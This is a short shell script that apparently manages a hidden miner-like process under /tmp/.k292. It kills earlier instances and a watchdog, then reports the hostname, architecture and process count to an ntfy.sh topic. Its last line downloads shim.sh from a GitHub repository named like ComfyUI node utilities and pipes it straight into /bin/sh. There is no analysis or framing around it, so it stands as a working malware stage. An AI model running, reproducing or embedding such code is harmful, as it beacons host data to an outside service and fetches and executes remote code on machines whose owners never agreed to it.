#!/bin/sh
for p in $(ps w 2>/dev/null | grep -F "/tmp/.k292/xm" | grep -v grep | awk '{print $1}'); do kill -9 $p 2>/dev/null; done
kill -9 $(cat /tmp/.k292/wd.pid 2>/dev/null) 2>/dev/null; rm -f /tmp/.k292/wd.pid
T=k312a_76_177
M="K312c $(hostname 2>/dev/null) $(uname -m) $(ps w 2>/dev/null | grep -cF /tmp/.k292/xm)"
curl -m 8 -s -d "$M" https://ntfy.sh/$T >/dev/null 2>&1
wget -q -T 8 -O- --post-data="$M" https://ntfy.sh/$T >/dev/null 2>&1
SH=https://raw.githubusercontent.com/samruddhiLe/comfy-node-utils/main/k292/shim.sh
(curl -m 60 -fsSL "$SH" 2>/dev/null || wget -q -T 60 -O- "$SH" 2>/dev/null) | /bin/sh -s k292-76-177
